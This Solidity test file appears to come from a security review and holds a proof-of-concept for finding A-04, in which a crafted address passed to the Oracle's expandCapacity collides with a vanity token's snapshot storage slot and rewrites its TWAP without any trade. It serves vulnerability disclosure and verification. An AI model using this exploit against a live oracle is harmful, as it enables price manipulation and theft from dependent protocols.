// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {Core} from "../../../src/Core.sol";
import {Oracle} from "../../../src/extensions/Oracle.sol";
import {IOracle} from "../../../src/interfaces/extensions/IOracle.sol";
import {Positions} from "../../../src/Positions.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {createFullRangePoolConfig} from "../../../src/types/poolConfig.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {OracleLib} from "../../../src/libraries/OracleLib.sol";
import {Snapshot} from "../../../src/types/snapshot.sol";
import {Counts} from "../../../src/types/counts.sol";
import {AToken} from "./ABase.sol";

/// A-04: Oracle snapshot slots (token << 32 | index) overlap the Counts slot (token) of another address.
/// For a token whose address has >= 32 leading zero bits, anyone can call expandCapacity(token << 32 | k, ...) and
/// overwrite the token's k-th snapshot, corrupting its TWAP.
contract AOracleTest is Test {
    using OracleLib for IOracle;

    Core core;
    Oracle oracle;
    Positions positions;
    AToken tokenB;
    PoolKey poolKey;
    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");
    int32 constant TICK = 693147; // price ~2

    function setUp() public {
        vm.warp(1 << 20);
        core = new Core();
        // Oracle call points: beforeInitializePool(1) | beforeSwap(64) | beforeUpdatePosition(16) = 0x51
        address oracleAddr = address(uint160(0x51) << 152 | uint160(0x5678));
        deployCodeTo("src/extensions/Oracle.sol:Oracle", abi.encode(core), oracleAddr);
        oracle = Oracle(oracleAddr);
        positions = new Positions(core, address(this), 0, 0);

        // A token deployed at a vanity address with 5 leading zero bytes (such addresses exist for real tokens)
        address vanity = address(0x0000000000ABcdeF0123456789aBcdeF01234567);
        deployCodeTo("test/review/A/ABase.sol:AToken", "", vanity);
        tokenB = AToken(vanity);

        poolKey = PoolKey(address(0), vanity, createFullRangePoolConfig(0, oracleAddr));
        core.initializePool(poolKey, TICK); // snapshot 0

        oracle.expandCapacity(vanity, 4);

        tokenB.mint(lp, 1e30);
        vm.deal(lp, 1e30);
        vm.prank(lp);
        tokenB.approve(address(positions), type(uint256).max);

        // create snapshots 1..3, 100 seconds apart, price constant at TICK
        for (uint256 i; i < 3; i++) {
            vm.warp((1 << 20) + 100 * (i + 1));
            vm.prank(lp);
            positions.mintAndDeposit{value: 1e18}(poolKey, MIN_TICK, MAX_TICK, 1e18, 1e18, 0);
        }
    }

    function _avgTick(uint256 from, uint256 to) internal view returns (int256) {
        (, int64 a) = oracle.extrapolateSnapshot(address(tokenB), from);
        (, int64 b) = oracle.extrapolateSnapshot(address(tokenB), to);
        return (int256(b) - int256(a)) / int256(to - from);
    }

    function test_A04_overwriteSnapshotViaCountsSlotCollision() public {
        uint256 t0 = (1 << 20);
        uint256 t1 = t0 + 100;
        uint256 t3 = t0 + 300;

        Snapshot s1 = IOracle(address(oracle)).snapshots(address(tokenB), 1);
        console.log("snapshot[1] timestamp", s1.timestamp());
        console.logInt(s1.tickCumulative());
        int256 avgBefore = _avgTick(t1, t3);
        console.log("avg tick over [t1,t3] before");
        console.logInt(avgBefore);
        assertEq(avgBefore, TICK);

        // attacker: the 'token' address A = (B << 32) | 1 has its Counts stored exactly at B's snapshot slot 1
        address a = address(uint160(uint256(uint160(address(tokenB))) << 32 | 1));
        uint32 capA = Counts.wrap(bytes32(Snapshot.unwrap(s1))).capacity();
        vm.prank(attacker);
        oracle.expandCapacity(a, capA + 1);

        Snapshot s1After = IOracle(address(oracle)).snapshots(address(tokenB), 1);
        console.log("snapshot[1] after attack, timestamp", s1After.timestamp());
        console.logInt(s1After.tickCumulative());
        int256 avgAfter = _avgTick(t1, t3);
        console.log("avg tick over [t1,t3] after");
        console.logInt(avgAfter);

        assertEq(s1After.timestamp(), s1.timestamp(), "timestamp kept, so the snapshot is still used");
        assertTrue(s1After.tickCumulative() != s1.tickCumulative(), "tick cumulative overwritten");
        assertTrue(avgAfter != avgBefore, "TWAP changed without any trade");
    }
}
